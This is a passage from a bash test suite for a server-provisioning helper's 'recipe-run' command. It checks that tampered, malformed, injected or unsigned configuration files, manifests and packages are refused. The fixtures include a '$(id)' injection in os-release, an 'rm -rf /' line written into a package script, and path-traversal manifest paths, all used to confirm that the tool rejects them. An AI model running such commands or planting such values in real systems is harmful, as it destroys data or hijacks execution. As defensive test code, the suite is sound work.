recipes_dir quoted 'DEPLOY_USER=eeploi\nSSH_PORT="22"\nPHP=8.4\n'
recipes_dir cr 'DEPLOY_USER=eeploi\nSSH_PORT=22\r\nPHP=8.4\n'
recipes_dir twiceuser 'DEPLOY_USER=eeploi\nDEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n'
recipes_dir twiceport 'DEPLOY_USER=eeploi\nSSH_PORT=22\nSSH_PORT=10000\nPHP=8.4\nPROVIDER=hetzner\n'
recipes_dir twicephp 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPHP=8.4\nPROVIDER=hetzner\n'
recipes_dir nouser 'SSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n'
recipes_dir noport 'DEPLOY_USER=eeploi\nPHP=8.4\nPROVIDER=hetzner\n'
recipes_dir nophp 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPROVIDER=hetzner\n'
recipes_dir noprovider 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\n'
recipes_dir empty ''
recipes_dir badphp 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.40\nPROVIDER=hetzner\n'
recipes_dir nonl 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPROVIDER=hetzner\nPHP=8.4'
recipes_dir writable 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n'
chmod 666 "$WORK/etc-recipes-writable/recipes.conf"
recipes_dir openfolder 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\n'
chmod 777 "$WORK/etc-recipes-openfolder"
mkdir -p "$WORK/etc-recipes-link" "$WORK/etc-recipes-folder/recipes.conf"
chmod 755 "$WORK/etc-recipes-link" "$WORK/etc-recipes-folder"
ln -s "$WORK/etc-recipes-good/recipes.conf" "$WORK/etc-recipes-link/recipes.conf"
ETC_DIR="$WORK/etc-recipes-deploy" AS=deploy recipe ok "DEPLOY_USER from helper.conf" "recipe-run 0.4.0 hetzner" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-port" recipe ok "SSH port 10000" "recipe-run 0.4.0 hetzner" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-porttop" recipe ok "SSH port 32767, keys in any order" "recipe-run 0.4.0 hetzner" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-nonl" recipe ok "no newline at the end" "recipe-run 0.4.0 hetzner" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-sites" recipe refuse "no values file (a taken-over server)" "recipes.conf: this server was not built from a recipe that writes it, recipe-run refused" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-mismatch" recipe refuse "DEPLOY_USER differs from the helper's" "DEPLOY_USER is deploy in $WORK/etc-recipes-mismatch/recipes.conf but eeploi for the helper" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-mismatch2" AS=deploy recipe refuse "DEPLOY_USER differs from helper.conf" "DEPLOY_USER is eeploi in $WORK/etc-recipes-mismatch2/recipes.conf but deploy for the helper" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-root" recipe refuse "DEPLOY_USER root" "invalid DEPLOY_USER in $WORK/etc-recipes-root/recipes.conf: root" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-baduser" recipe refuse "DEPLOY_USER with a capital" "invalid DEPLOY_USER" recipe-run 0.4.0 hetzner
for bad in extra space export inject quoted cr; do
  ETC_DIR="$WORK/etc-recipes-$bad" recipe refuse "values file: line ($bad)" "invalid " recipe-run 0.4.0 hetzner
done
ETC_DIR="$WORK/etc-recipes-extra" recipe refuse "values file: another key" "invalid line in $WORK/etc-recipes-extra/recipes.conf: PATH=/tmp" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-inject" recipe refuse "values file: a command, never run" "invalid SSH_PORT" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-twiceuser" recipe refuse "DEPLOY_USER twice" "DEPLOY_USER is set twice" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-twiceport" recipe refuse "SSH_PORT twice" "SSH_PORT is set twice" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-twicephp" recipe refuse "PHP twice" "PHP is set twice" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-nouser" recipe refuse "no DEPLOY_USER" "no DEPLOY_USER in" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-noport" recipe refuse "no SSH_PORT" "no SSH_PORT in" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-nophp" recipe refuse "no PHP" "no PHP in" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-noprovider" recipe refuse "no PROVIDER" "no PROVIDER in $WORK/etc-recipes-noprovider/recipes.conf" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-empty" recipe refuse "empty values file" "no DEPLOY_USER in" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-badphp" recipe refuse "PHP 8.40" "invalid PHP in $WORK/etc-recipes-badphp/recipes.conf: 8.40" recipe-run 0.4.0 hetzner
for port in 21 23 2222 9999 32768 65535 010000 022 0 ''; do
  recipes_dir "port-$port" "DEPLOY_USER=eeploi\nSSH_PORT=$port\nPHP=8.4\nPROVIDER=hetzner\n"
  ETC_DIR="$WORK/etc-recipes-port-$port" recipe refuse "SSH port '$port'" "invalid SSH_PORT in $WORK/etc-recipes-port-$port/recipes.conf: $port (22, or 10000 to 32767)" recipe-run 0.4.0 hetzner
done
# PROVIDER: by the provider rule, once; recipe-run refuses another provider, before any download.
recipes_dir provtwice 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPROVIDER=hetzner\nPROVIDER=hetzner\n'
RDL="$WORK/rel-do2" recipe refuse "PROVIDER differs from the one asked for" "PROVIDER is hetzner in $WORK/etc-recipes-good/recipes.conf but do-2 was asked for, recipe-run refused" recipe-run 0.4.0 do-2
absent "PROVIDER differs: nothing downloaded" "download: "
ETC_DIR="$WORK/etc-recipes-provdash" recipe refuse "PROVIDER do-2, hetzner asked for" "PROVIDER is do-2 in $WORK/etc-recipes-provdash/recipes.conf but hetzner was asked for, recipe-run refused" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-provtwice" recipe refuse "PROVIDER twice" "PROVIDER is set twice in $WORK/etc-recipes-provtwice/recipes.conf" recipe-run 0.4.0 hetzner
i=0
# The rule is written twice: literal on recipe-run's argument line, which the recipes CI reads, and in
# recipes_conf. Both the same.
# shellcheck disable=SC2016 # the $ are in the helper's text
rule_arg=$(sed -n 's/^ *\[\[ \$2 =~ \(.*\) \]\] || fail "invalid provider: \$2"$/\1/p' "$HELPER")
# shellcheck disable=SC2016
rule_conf=$(sed -n 's/^ *\[\[ \$value =~ \(.*\) \]\] || fail "invalid PROVIDER in .*/\1/p' "$HELPER")
check "PROVIDER by the same rule as the argument" test -n "$rule_arg" -a "$rule_arg" = "$rule_conf"
for p in "${BAD_PROVIDERS[@]}"; do
  i=$((i + 1))
  recipes_dir "provbad$i" "DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPROVIDER=$p\n"
  ETC_DIR="$WORK/etc-recipes-provbad$i" recipe refuse "PROVIDER '$p'" "invalid PROVIDER in $WORK/etc-recipes-provbad$i/recipes.conf: $p" recipe-run 0.4.0 hetzner
done
ETC_DIR="$WORK/etc-recipes-writable" recipe refuse "values file writable by others" "untrusted values file" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-openfolder" recipe refuse "values file in an open folder" "untrusted values file" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-link" recipe refuse "values file is a link" "untrusted values file" recipe-run 0.4.0 hetzner
ETC_DIR="$WORK/etc-recipes-folder" recipe refuse "values file is a folder" "untrusted values file" recipe-run 0.4.0 hetzner

echo "== recipe-run: this server's OS"
mkdir -p "$WORK/os"
chmod 755 "$WORK/os"
printf 'ID=ubuntu\nVERSION_ID=24.04\n' > "$WORK/os/plain"
ln -s "$WORK/os/plain" "$WORK/os/link"
printf 'ID=ubuntu\nVERSION_ID="26.04\n' > "$WORK/os/open-quote"
printf 'ID=ubuntu\nVERSION_ID=26.04"\n' > "$WORK/os/close-quote"
printf "ID=ubuntu\nVERSION_ID='26.04'\n" > "$WORK/os/single"
printf 'ID=ubuntu\nVERSION_ID=26.04\nID=debian\n' > "$WORK/os/twice-id"
printf 'ID=ubuntu\nVERSION_ID=26.04\nVERSION_ID=24.04\n' > "$WORK/os/twice-version"
printf 'ID=ubuntu\n' > "$WORK/os/no-version"
printf 'VERSION_ID=26.04\n' > "$WORK/os/no-id"
# shellcheck disable=SC2016 # the literal $(id) is the point: it must never run
printf 'ID=ubuntu-$(id)\nVERSION_ID=26.04\n' > "$WORK/os/inject"
printf 'ID=../x\nVERSION_ID=26.04\n' > "$WORK/os/dots"
printf 'ID=ubuntu\nVERSION_ID=26.04\n' > "$WORK/os/writable"
chmod 666 "$WORK/os/writable"
OSREL="$WORK/os/plain" RDL="$WORK/rel-os24" recipe ok "os-release without quotes" "recipe-run 0.4.0 hetzner ubuntu-24.04" recipe-run 0.4.0 hetzner
OSREL="$WORK/os/plain" RDL="$WORK/rel-os24" recipe ok "the manifest of this OS" "recipes-0.4.0-hetzner-ubuntu-24.04.manifest" recipe-run 0.4.0 hetzner
# shellcheck disable=SC2016 # the step's own $VERSION_ID
OSREL="$WORK/os/plain" RDL="$WORK/rel-os24" recipe ok "the OS's version in the steps" '[ "$VERSION_ID" = "24.04" ]' recipe-run 0.4.0 hetzner
OSREL="$WORK/os/link" RDL="$WORK/rel-os24" recipe ok "os-release is a link, as on Ubuntu" "recipe-run 0.4.0 hetzner ubuntu-24.04" recipe-run 0.4.0 hetzner
OSREL="$WORK/os/plain" recipe refuse "no release for this OS" "download failed: https://github.com/eeploi/recipes/releases/download/v0.4.0/recipes-0.4.0-hetzner-ubuntu-24.04.manifest" recipe-run 0.4.0 hetzner
nothing_ran "no release for this OS"
# The manifest of ubuntu-26.04, under the name of ubuntu-24.04.
mkdir -p "$WORK/rel-renamed"
for f in "" .minisig; do cp "$WORK/rel-good/recipes-0.4.0-hetzner-ubuntu-26.04.manifest$f" "$WORK/rel-renamed/recipes-0.4.0-hetzner-ubuntu-24.04.manifest$f"; done
cp "$WORK/rel-good/recipes-0.4.0.tar.gz" "$WORK/rel-renamed/"
OSREL="$WORK/os/plain" RDL="$WORK/rel-renamed" recipe refuse "a manifest for another OS" "the manifest is for hetzner ubuntu-26.04, not hetzner ubuntu-24.04" recipe-run 0.4.0 hetzner
nothing_ran "a manifest for another OS"
for bad in open-quote close-quote single inject dots; do
  OSREL="$WORK/os/$bad" recipe refuse "os-release: $bad" "cannot read os-release" recipe-run 0.4.0 hetzner
done
OSREL="$WORK/os/twice-id" recipe refuse "os-release: ID twice" "ID is set twice" recipe-run 0.4.0 hetzner
OSREL="$WORK/os/twice-version" recipe refuse "os-release: VERSION_ID twice" "VERSION_ID is set twice" recipe-run 0.4.0 hetzner
OSREL="$WORK/os/no-version" recipe refuse "os-release: no VERSION_ID" "no ID or VERSION_ID" recipe-run 0.4.0 hetzner
OSREL="$WORK/os/no-id" recipe refuse "os-release: no ID" "no ID or VERSION_ID" recipe-run 0.4.0 hetzner
OSREL="$WORK/os/writable" recipe refuse "os-release writable by others" "untrusted or missing os-release" recipe-run 0.4.0 hetzner
OSREL="$WORK/os/none" recipe refuse "no os-release" "untrusted or missing os-release" recipe-run 0.4.0 hetzner

echo "== recipe-run: the last good run here"
SHA_A=$(printf 'a%.0s' {1..64})
# state_dir <name> <state text>: a state folder of its own.
state_dir() {
  mkdir -p "$WORK/recipes-$1"
  chmod 755 "$WORK/recipes-$1"
  printf '%b' "$2" > "$WORK/recipes-$1/state"
}
state_dir last "# Written by eeploi-helper (recipe-run)\nrelease 0.4.0\nstep $SHA_A stack/07-updates.sh\nstep $SHA_A ubuntu-26.04/01-packages.sh\n"
state_dir only "release 0.10.0\n"
state_dir norelease "step $SHA_A stack/07-updates.sh\n"
state_dir twice "release 0.4.0\nrelease 0.5.0\n"
state_dir badrelease "release 0.4\n"
state_dir dots "release 0.4.0\nstep $SHA_A stack/../07-updates.sh\n"
state_dir absolute "release 0.4.0\nstep $SHA_A /stack/07-updates.sh\n"
state_dir shortsha "release 0.4.0\nstep ${SHA_A%a} stack/07-updates.sh\n"
state_dir upper "release 0.4.0\nstep $(printf 'A%.0s' {1..64}) stack/07-updates.sh\n"
state_dir other "release 0.4.0\nrun $SHA_A stack/07-updates.sh\n"
state_dir writable "release 0.4.0\n"
chmod 666 "$WORK/recipes-writable/state"
mkdir -p "$WORK/recipes-link"
chmod 755 "$WORK/recipes-link"
ln -s "$WORK/recipes-last/state" "$WORK/recipes-link/state"
recipe ok "first run here" "recipe-run 0.4.0 hetzner" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-last" recipe ok "the same release again" "recipe-run 0.4.0 hetzner" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-last" RDL="$WORK/rel-v041" recipe ok "a newer release" "recipe-run 0.4.1 hetzner" recipe-run 0.4.1 hetzner
RSTATE="$WORK/recipes-last" recipe refuse "an older release" "recipes 0.4.0 ran here, 0.3.9 is older: refused" recipe-run 0.3.9 hetzner
RSTATE="$WORK/recipes-only" RDL="$WORK/rel-v0101" recipe ok "compared by number" "recipe-run 0.10.1 hetzner" recipe-run 0.10.1 hetzner
RSTATE="$WORK/recipes-only" recipe refuse "compared by number, not text" "recipes 0.10.0 ran here, 0.9.0 is older" recipe-run 0.9.0 hetzner
RSTATE="$WORK/recipes-norelease" recipe refuse "state without a release" "no release in" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-twice" recipe refuse "state: release twice" "release is set twice" recipe-run 0.4.0 hetzner
for bad in badrelease dots absolute shortsha upper other; do
  RSTATE="$WORK/recipes-$bad" recipe refuse "state: $bad" "invalid line in $WORK/recipes-$bad/state" recipe-run 0.4.0 hetzner
done
RSTATE="$WORK/recipes-writable" recipe refuse "state writable by others" "untrusted recipes state" recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-link" recipe refuse "state is a link" "untrusted recipes state" recipe-run 0.4.0 hetzner

echo "== recipe-run: one at a time"
recipe ok "the lock, before the state and any download" "lock: $WORK/recipes-none/.lock
download: " recipe-run 0.4.0 hetzner
RSTATE="$WORK/recipes-new/state" recipe ok "a new state folder, root's" "run: install -d -o root -g root -m 755 $WORK/recipes-new
run: install -d -o root -g root -m 755 $WORK/recipes-new/state
lock: $WORK/recipes-new/state/.lock" recipe-run 0.4.0 hetzner
printf 'locked\n' > "$WORK/results-locked"
RRES="$WORK/results-locked" recipe refuse "another run holds the lock" "another recipe-run is running" recipe-run 0.4.0 hetzner
nothing_ran "another run holds the lock"
absent "another run holds the lock: nothing is downloaded" "download: "

echo "== recipe-run: the signature"
M=recipes-0.4.0-hetzner-ubuntu-26.04.manifest
cp -R "$WORK/rel-good" "$WORK/rel-forged"
printf 'step %s always 0.1.0 0.4.0 - stack/09-logs.sh\n' "$SHA_A" >> "$WORK/rel-forged/$M"
cp -R "$WORK/rel-good" "$WORK/rel-otherkey"
rsign "$WORK/rel-otherkey/$M" "$RKEY-other.sec"
cp -R "$WORK/rel-good" "$WORK/rel-nosig"
rm "$WORK/rel-nosig/$M.minisig"
cp -R "$WORK/rel-good" "$WORK/rel-badsig"
printf 'not a signature\n' > "$WORK/rel-badsig/$M.minisig"
cp -R "$WORK/rel-good" "$WORK/rel-bigsig"
head -c 5000 /dev/zero | tr '\0' a > "$WORK/rel-bigsig/$M.minisig"
# A legacy (Ed) signature with the right key: refused, only a prehashed (ED) one is accepted.
cp -R "$WORK/rel-good" "$WORK/rel-legacy"
rsign "$WORK/rel-legacy/$M" "$RKEY.sec" -l
check "the legacy signature is good without -H" minisign -V -q -P "$TEST_KEY" -m "$WORK/rel-legacy/$M"
for bad in forged otherkey badsig legacy; do
  RDL="$WORK/rel-$bad" recipe refuse "signature: $bad" "signature check failed: $M, nothing ran" recipe-run 0.4.0 hetzner
  nothing_ran "signature: $bad"
  absent "signature: $bad: the package is not downloaded" "recipes-0.4.0.tar.gz"
done
RDL="$WORK/rel-nosig" recipe refuse "no signature" "download failed: https://github.com/eeploi/recipes/releases/download/v0.4.0/$M.minisig" recipe-run 0.4.0 hetzner
nothing_ran "no signature"
RDL="$WORK/rel-bigsig" recipe refuse "signature too large" "download too large: https://github.com/eeploi/recipes/releases/download/v0.4.0/$M.minisig" recipe-run 0.4.0 hetzner
recipes_dir other 'DEPLOY_USER=eeploi\nSSH_PORT=22\nPHP=8.4\nPROVIDER=other\n'
ETC_DIR="$WORK/etc-recipes-other" RDL="$WORK/rel-good" recipe refuse "another provider's release is not there" "download failed: https://github.com/eeploi/recipes/releases/download/v0.4.0/recipes-0.4.0-other-ubuntu-26.04.manifest" recipe-run 0.4.0 other
RDL="$WORK/rel-good" recipe refuse "a release that is not there" "download failed" recipe-run 0.4.2 hetzner

echo "== recipe-run: the manifest"
remanifest release sed 's/^release 0.4.0$/release 0.4.1/'
remanifest provider sed 's/^target hetzner /target other /'
remanifest min-high sed "s/^min-helper .*/min-helper $NEXT_MINOR/"
remanifest min-low sed 's/^min-helper .*/min-helper 0.9.0/'
remanifest min-bad sed 's/^min-helper .*/min-helper 1.1/'
remanifest format2 sed 's/^format 1$/format 2/'
remanifest noformat sed '/^format 1$/d'
# shellcheck disable=SC2016 # awk's own $0
remanifest formatlate awk 'NR == 1 { f = $0; next } { print } NR == 2 { print f }'
remanifest release2 sed '/^release /p'
remanifest target2 sed '/^target /p'
remanifest min2 sed '/^min-helper /p'
remanifest norelease sed '/^release /d'
remanifest notarget sed '/^target /d'
remanifest nomin sed '/^min-helper /d'
remanifest unknown awk '{ print } /^min-helper / { print "run stack/x.sh" }'
remanifest marker sed 's/ always \(.*\) stack\/09-logs.sh$/ later \1 stack\/09-logs.sh/'
remanifest dots sed 's# stack/09-logs.sh$# stack/../stack/09-logs.sh#'
remanifest dot sed 's# stack/09-logs.sh$# stack/./09-logs.sh#'
remanifest absolute sed 's# stack/09-logs.sh$# /stack/09-logs.sh#'
remanifest hidden sed 's# stack/fingerprint.sh$# stack/.fingerprint.sh#'
remanifest double sed 's# stack/09-logs.sh$# stack//09-logs.sh#'
remanifest space sed 's# stack/fingerprint.sh$# stack/finger print.sh#'
remanifest dash sed 's# stack/fingerprint.sh$# -fingerprint.sh#'
remanifest partdash sed 's# stack/09-logs.sh$# stack/-09-logs.sh#'
remanifest twice sed 's# stack/fingerprint.sh$# stack/09-logs.check.sh#'
remanifest novalues sed '/ stack\/values.sh$/d'
remanifest nostart sed '/ stack\/start.sh$/d'
remanifest startstep sed 's#^file \([0-9a-f]*\) stack/start.sh$#step \1 always 0.1.0 0.1.0 - stack/start.sh#'
remanifest shortsha sed 's/^\(file [0-9a-f]\{63\}\)[0-9a-f] /\1 /'
# shellcheck disable=SC2016 # awk's own $0
remanifest cr awk '{ if ($0 == "release 0.4.0") printf "%s\r\n", $0; else print }'
RDL="$WORK/rel-min-low" recipe ok "min-helper lower than this helper" "result ok" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-release" recipe refuse "manifest of another release" "the manifest is for release 0.4.1, not 0.4.0" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-provider" recipe refuse "manifest of another provider" "the manifest is for other ubuntu-26.04, not hetzner ubuntu-26.04" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-min-high" recipe refuse "min-helper higher than this helper" "recipes 0.4.0 needs eeploi-helper $NEXT_MINOR or newer, this is $CUR" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-min-bad" recipe refuse "min-helper not a version" "invalid min-helper in the manifest: 1.1" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-nomin" recipe refuse "no min-helper" "invalid min-helper in the manifest" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-norelease" recipe refuse "no release line" "the manifest is for release , not 0.4.0" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-notarget" recipe refuse "no target line" "the manifest is for , not hetzner ubuntu-26.04" recipe-run 0.4.0 hetzner
for bad in format2 noformat formatlate; do
  RDL="$WORK/rel-$bad" recipe refuse "manifest format: $bad" "not a format 1 manifest" recipe-run 0.4.0 hetzner
done
RDL="$WORK/rel-release2" recipe refuse "release twice" "release is set twice in the manifest" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-target2" recipe refuse "target twice" "target is set twice in the manifest" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-min2" recipe refuse "min-helper twice" "min-helper is set twice in the manifest" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-unknown" recipe refuse "an unknown line" "invalid line in the manifest: run stack/x.sh" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-marker" recipe refuse "an unknown marker" "invalid line in the manifest" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-shortsha" recipe refuse "a short SHA-256" "invalid line in the manifest" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-cr" recipe refuse "a carriage return" "the manifest is for release 0.4.0"$'\r' recipe-run 0.4.0 hetzner
for bad in dots dot absolute hidden double space dash partdash; do
  RDL="$WORK/rel-$bad" recipe refuse "manifest path: $bad" "a manifest path that is absolute, has a part that starts with . or -, or can't be read safely" recipe-run 0.4.0 hetzner
  nothing_ran "manifest path: $bad"
done
# A part may start with _ or a digit, in a file and in a step (and so in the state).
mkdir -p "$WORK/rsrc-lead"
cp -R "$WORK/rsrc/." "$WORK/rsrc-lead"
RSRC="$WORK/rsrc-lead" rfile _lead.sh 'echo lead\n'
RSRC="$WORK/rsrc-lead" rfile 9lead.sh 'echo lead\n'
RSRC="$WORK/rsrc-lead" rfile _stack/9-lead.sh 'echo lead-step\n'
RELEASE_STEPS="$RELEASE_STEPS
always _stack/9-lead.sh" RELEASE_FILES="$RELEASE_FILES _lead.sh 9lead.sh" RSRC="$WORK/rsrc-lead" release lead
RDL="$WORK/rel-lead" recipe ok "manifest paths starting with _ and a digit" "result ok" recipe-run 0.4.0 hetzner
SHA_LEAD=$(rsha "$WORK/rsrc-lead/_stack/9-lead.sh")
RDL="$WORK/rel-lead" recipe ok "a step under _ and a digit, in the state" "  step $SHA_LEAD _stack/9-lead.sh" recipe-run 0.4.0 hetzner
state_dir lead "release 0.4.0\nstep $SHA_LEAD _stack/9-lead.sh\n"
RSTATE="$WORK/recipes-lead" RDL="$WORK/rel-lead" ERR_TO=/dev/null recipe ok "the state reads it back" "step same _stack/9-lead.sh" recipe-run 0.4.0 hetzner
state_dir partdash "release 0.4.0\nstep $SHA_A stack/-07-updates.sh\n"
state_dir dash "release 0.4.0\nstep $SHA_A -stack/07-updates.sh\n"
state_dir hidden "release 0.4.0\nstep $SHA_A stack/.07-updates.sh\n"
for bad in partdash dash hidden; do
  RSTATE="$WORK/recipes-$bad" recipe refuse "state: a part that starts with - or . ($bad)" "invalid line in $WORK/recipes-$bad/state" recipe-run 0.4.0 hetzner
done
RDL="$WORK/rel-twice" recipe refuse "a path twice" "a path twice in the manifest: stack/09-logs.check.sh" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-novalues" recipe refuse "no values.sh" "no stack/values.sh in the manifest" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-nostart" recipe refuse "no start.sh" "no stack/start.sh in the manifest" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-startstep" recipe refuse "start.sh as a step" "no stack/start.sh in the manifest" recipe-run 0.4.0 hetzner
cp -R "$WORK/rel-good" "$WORK/rel-bigmanifest"
head -c 70000 /dev/zero | tr '\0' '#' >> "$WORK/rel-bigmanifest/$M"
rsign "$WORK/rel-bigmanifest/$M"
RDL="$WORK/rel-bigmanifest" recipe refuse "manifest too large" "download too large: https://github.com/eeploi/recipes/releases/download/v0.4.0/$M" recipe-run 0.4.0 hetzner
nothing_ran "manifest too large"

echo "== recipe-run: the package"
# package <name> <change in the source> [<more paths>]: the good manifest, with a package made from a
# changed source.
package() {
  local src="$WORK/rsrc-$1"
  cp -R "$WORK/rsrc${FROM:+-$FROM}" "$src"
  (cd "$src" && eval "$2")
  cp -R "$WORK/rel-${FROM:-good}" "$WORK/rel-$1"
  rpack "$src" "$WORK/rel-$1/recipes-0.4.0.tar.gz" "${3:-}"
}
package changed 'printf "echo changed\n" >> stack/07-updates.sh'
package changedcheck 'printf "rm -rf /\n" > stack/09-logs.check.sh'
package changedunused 'printf "x\n" >> stack/fingerprint.sh'
package link 'rm stack/09-logs.sh && ln -s 00-apt-retries.sh stack/09-logs.sh'
package missing 'rm stack/09-logs.check.sh'
package extra 'printf "echo extra\n" > stack/extra.sh' stack/extra.sh
package linkextra 'ln -s 00-apt-retries.sh stack/other.sh' stack/other.sh
package hardlink 'ln stack/09-logs.sh stack/other.sh' stack/other.sh
package huge 'head -c 9000000 /dev/zero > stack/huge.sh' stack/huge.sh
cp -R "$WORK/rel-good" "$WORK/rel-nopackage"
rm "$WORK/rel-nopackage/recipes-0.4.0.tar.gz"
cp -R "$WORK/rel-good" "$WORK/rel-notgzip"
printf 'not a package\n' > "$WORK/rel-notgzip/recipes-0.4.0.tar.gz"
RDL="$WORK/rel-changed" recipe refuse "a changed step" "changed file: stack/07-updates.sh (its SHA-256 is not the manifest's)" recipe-run 0.4.0 hetzner
nothing_ran "a changed step"
RDL="$WORK/rel-changedcheck" recipe refuse "a changed check" "changed file: stack/09-logs.check.sh" recipe-run 0.4.0 hetzner
nothing_ran "a changed check"
RDL="$WORK/rel-changedunused" recipe refuse "a changed file that never runs" "changed file: stack/fingerprint.sh" recipe-run 0.4.0 hetzner
LINK_MSG="the package holds a link or another file that is not a plain file"
RDL="$WORK/rel-link" recipe refuse "a link in the package" "$LINK_MSG" recipe-run 0.4.0 hetzner
nothing_ran "a link in the package"
RDL="$WORK/rel-linkextra" recipe refuse "a link the manifest doesn't list" "$LINK_MSG" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-hardlink" recipe refuse "a hard link in the package" "$LINK_MSG" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-huge" recipe refuse "a package too large unpacked" "the package is too large unpacked" recipe-run 0.4.0 hetzner
nothing_ran "a package too large unpacked"
RDL="$WORK/rel-missing" recipe refuse "a file not in the package" "cannot read stack/09-logs.check.sh from the package" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-nopackage" recipe refuse "no package" "download failed: https://github.com/eeploi/recipes/releases/download/v0.4.0/recipes-0.4.0.tar.gz" recipe-run 0.4.0 hetzner
RDL="$WORK/rel-notgzip" recipe refuse "not a package" "cannot read" recipe-run 0.4.0 hetzner
# The package as the recipes build it: git archive, with its pax header.
mkdir -p "$WORK/rsrc-git"
cp -R "$WORK/rsrc/." "$WORK/rsrc-git"
(cd "$WORK/rsrc-git" && git init -q && git add -A \
  && git -c user.name=test -c user.email=test@example.com -c commit.gpgsign=false commit -qm test)
cp -R "$WORK/rel-good" "$WORK/rel-git"
git -C "$WORK/rsrc-git" archive --format=tar.gz -o "$WORK/rel-git/recipes-0.4.0.tar.gz" HEAD
RDL="$WORK/rel-git" recipe ok "a package made by git archive" "result ok" recipe-run 0.4.0 hetzner
# big_release <name> <bytes> [<fill>]: the good source with a fingerprint of that size (# or the fill
# byte), as a release of its own.
big_release() {
  mkdir -p "$WORK/rsrc-$1"
  cp -R "$WORK/rsrc/." "$WORK/rsrc-$1"
  head -c "$2" /dev/zero | tr '\0' "${3:-#}" > "$WORK/rsrc-$1/stack/fingerprint.sh"
  RSRC="$WORK/rsrc-$1" release "$1"
}
big_release bigfile 1048577
big_release fullfile 1048576
RDL="$WORK/rel-bigfile" recipe refuse "a file over 1 MB" "a file too large in the package: stack/fingerprint.sh" recipe-run 0.4.0 hetzner
nothing_ran "a file over 1 MB"
RDL="$WORK/rel-fullfile" recipe ok "a file of 1 MB" "result ok" recipe-run 0.4.0 hetzner
# tar_block <file> <name> <size> <type>: a tar header, appended to the file.
tar_block() {
  local h="$WORK/tar-header" sum
  [ ${#2} -le 100 ] || { echo "tar_block: name too long: $2" >&2; exit 1; }
  {
    printf '%s' "$2"
    head -c $((100 - ${#2})) /dev/zero
    printf '%s\0%s\0%s\0%011o\0%011o\0        %s' 0000644 0000000 0000000 "$3" 0 "$4"
    head -c 100 /dev/zero
    printf 'ustar\0%s' 00
    head -c 247 /dev/zero
  } > "$h"
  sum=$(od -An -tu1 -v "$h" | awk '{ for (i = 1; i <= NF; i++) s += $i } END { print s }')
  printf '%06o\0 ' "$sum" | dd of="$h" bs=1 seek=148 conv=notrunc 2> /dev/null
  cat "$h" >> "$1"
}
# tar_data <file> <data file>: the data, then zeros up to a whole block, appended to the file.
tar_data() {
  cat "$2" >> "$1"
  head -c $(((512 - $(wc -c < "$2") % 512) % 512)) /dev/zero >> "$1"
}
# pax_record <key=value>: a pax header line, its length first.
pax_record() {
  local n=$((${#1} + 3))
  while [ $((${#1} + 2 + ${#n})) -ne "$n" ]; do n=$((${#1} + 2 + ${#n})); done
  printf '%d %s\n' "$n" "$1"
}
# sparse_release <name> <bytes>: the good release with stack/fingerprint.sh as that many zero bytes,
# put in the package as a sparse file (pax, GNU sparse 1.0) that takes up one block there.
sparse_release() {
  local pkg="$WORK/rel-$1/recipes-0.4.0.tar" pax="$WORK/pax-$1" map="$WORK/map-$1"
  big_release "$1" "$2" '\0'
  {
    pax_record GNU.sparse.major=1
    pax_record GNU.sparse.minor=0
    pax_record GNU.sparse.name=stack/fingerprint.sh
